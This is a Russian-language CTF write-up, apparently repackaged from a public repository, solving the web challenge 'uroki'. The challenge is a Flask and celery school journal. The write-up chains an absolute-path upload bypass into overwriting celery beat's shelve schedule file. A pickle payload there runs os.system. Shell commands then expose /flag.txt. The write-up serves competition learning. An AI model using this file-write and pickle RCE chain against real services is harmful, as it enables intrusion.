# Райтап: uroki (web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-320D356DC27103B7`
> Repository: acisoru/ctfcup2026-quals
> Original path: web/uroki/solve/WRITEUP.md
> Source: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/web/uroki/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Ctfcup 2026 Quals
**Difficulty:** 

## Description

Электронный журнал на Flask + sqlite. Веб и celery под supervisord, стандартный набор функций: создать урок на произвольные дату и время (POST /lesson); в назначенное время урок помечается «пройденным» (celery task flip_lesson); прикрепить файл и скачать его (POST /lesson//upload, GET /lesson//file).

## Concept

Электронный журнал на Flask + sqlite. Веб и celery под supervisord, стандартный набор функций: создать урок на произвольные дату и время (POST /lesson); в назначенное время урок помечается «пройденным» (celery task flip_lesson); прикрепить файл и скачать его (POST /lesson//upload, GET /lesson//file).

## Objective

Reproduce the documented solution for Райтап: uroki (web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Произвольная запись: обход clean_name
- 1. Произвольная запись: обход clean_name (command 2)
- 2. Планировщик и рестарт воркера
- 2. Планировщик и рестарт воркера (command 2)

## Tools

python, file

## Phases

### analysis: 1. Произвольная запись: обход clean_name

Загрузка вложения (app/web.py) выглядит защищённой - имя проходит через clean_name() из app/storage.py: .. и обратные слэши отрезаются, но абсолютный путь регуляркой не покрывается. Дальше: os.path.join("/data/uploads", "/data/something") отбрасывает первый аргумент - итого можно просто передать полный путь к файлу.

```python
UNSAFE = re.compile(r"\.\.|\\|[\x00-\x1f]")

def clean_name(name):
    name = (name or "").strip()
    if UNSAFE.search(name):
        name = os.path.basename(name.replace("\\", "/"))
    ...
```

### analysis: 1. Произвольная запись: обход clean_name (command 2)

Загрузка вложения (app/web.py) выглядит защищённой - имя проходит через clean_name() из app/storage.py: .. и обратные слэши отрезаются, но абсолютный путь регуляркой не покрывается. Дальше: os.path.join("/data/uploads", "/data/something") отбрасывает первый аргумент - итого можно просто передать полный путь к файлу.

```python
def save_attachment(folder, file):
    path = os.path.join(folder, clean_name(file.filename))
```

### analysis: 2. Планировщик и рестарт воркера

Задачи по расписанию делает celery beat, встроенный в worker (worker -B). Из необычного остаётся только класс планировщика в конфиге celery в app/tasks.py: JournalScheduler (app/scheduler.py) - наследник стокового PersistentScheduler. У него расписание живёт в файле shelve (а shelve - это pickle). Имя файла берётся из дефолта beat_schedule_filename = "celerybeat-schedule" относительно cwd воркера, а воркер в supervisord.conf запущен с directory=/data. Итого состояние лежит в /data/celerybeat-sch

```python
beat_scheduler="app.scheduler:JournalScheduler",
```

### analysis: 2. Планировщик и рестарт воркера (command 2)

Задачи по расписанию делает celery beat, встроенный в worker (worker -B). Из необычного остаётся только класс планировщика в конфиге celery в app/tasks.py: JournalScheduler (app/scheduler.py) - наследник стокового PersistentScheduler. У него расписание живёт в файле shelve (а shelve - это pickle). Имя файла берётся из дефолта beat_schedule_filename = "celerybeat-schedule" относительно cwd воркера, а воркер в supervisord.conf запущен с directory=/data. Итого состояние лежит в /data/celerybeat-sch

```python
self._store = self._open_schedule()  # shelve.open(...)
self._create_schedule()  # self._store['entries'] -> pickle.loads(...)
```

### analysis: 2. Планировщик и рестарт воркера (command 3)

Задачи по расписанию делает celery beat, встроенный в worker (worker -B). Из необычного остаётся только класс планировщика в конфиге celery в app/tasks.py: JournalScheduler (app/scheduler.py) - наследник стокового PersistentScheduler. У него расписание живёт в файле shelve (а shelve - это pickle). Имя файла берётся из дефолта beat_schedule_filename = "celerybeat-schedule" относительно cwd воркера, а воркер в supervisord.conf запущен с directory=/data. Итого состояние лежит в /data/celerybeat-sch

```python
lid = db.create_lesson(...)
ops.apply_schedule_changes()
```

### analysis: 3. Нагрузка

Формат файла - gdbm (один файл без суффикса). Пейлоад - объект с reduce под ключом entries. Собирать надо в том же образе, в котором запускается таск (та же версия python и dbm):

```python
import os, shelve

class Run:
    def __reduce__(self):
        return (os.system, (command,))

db = shelve.open("/out/celerybeat-schedule")
db["entries"] = Run()
db.close()
```

### analysis: 4. Чтение флага

Копируем флаг в файл, который потом читаем через веб. Флаг после старта закрыт даже для владельца: entrypoint выставляет /flag.txt права 0000, владелец app (в раздатке этого нет, это можно вскрыть, имея RCE). Чтение - через chmod от владельца: Файл leak заранее можно прикрепить к уроку и скачать через GET /lesson//file.

```bash
chmod 0444 /flag.txt
cat /flag.txt > /data/uploads/leak
chmod 644 /data/uploads/leak
```

## Source

- Repository: `acisoru/ctfcup2026-quals`
- Path: `web/uroki/solve/WRITEUP.md`
- Commit: `a2b908b6fc9bcf44bf3aa8bad19b1932a167929c`
- URL: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/web/uroki/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
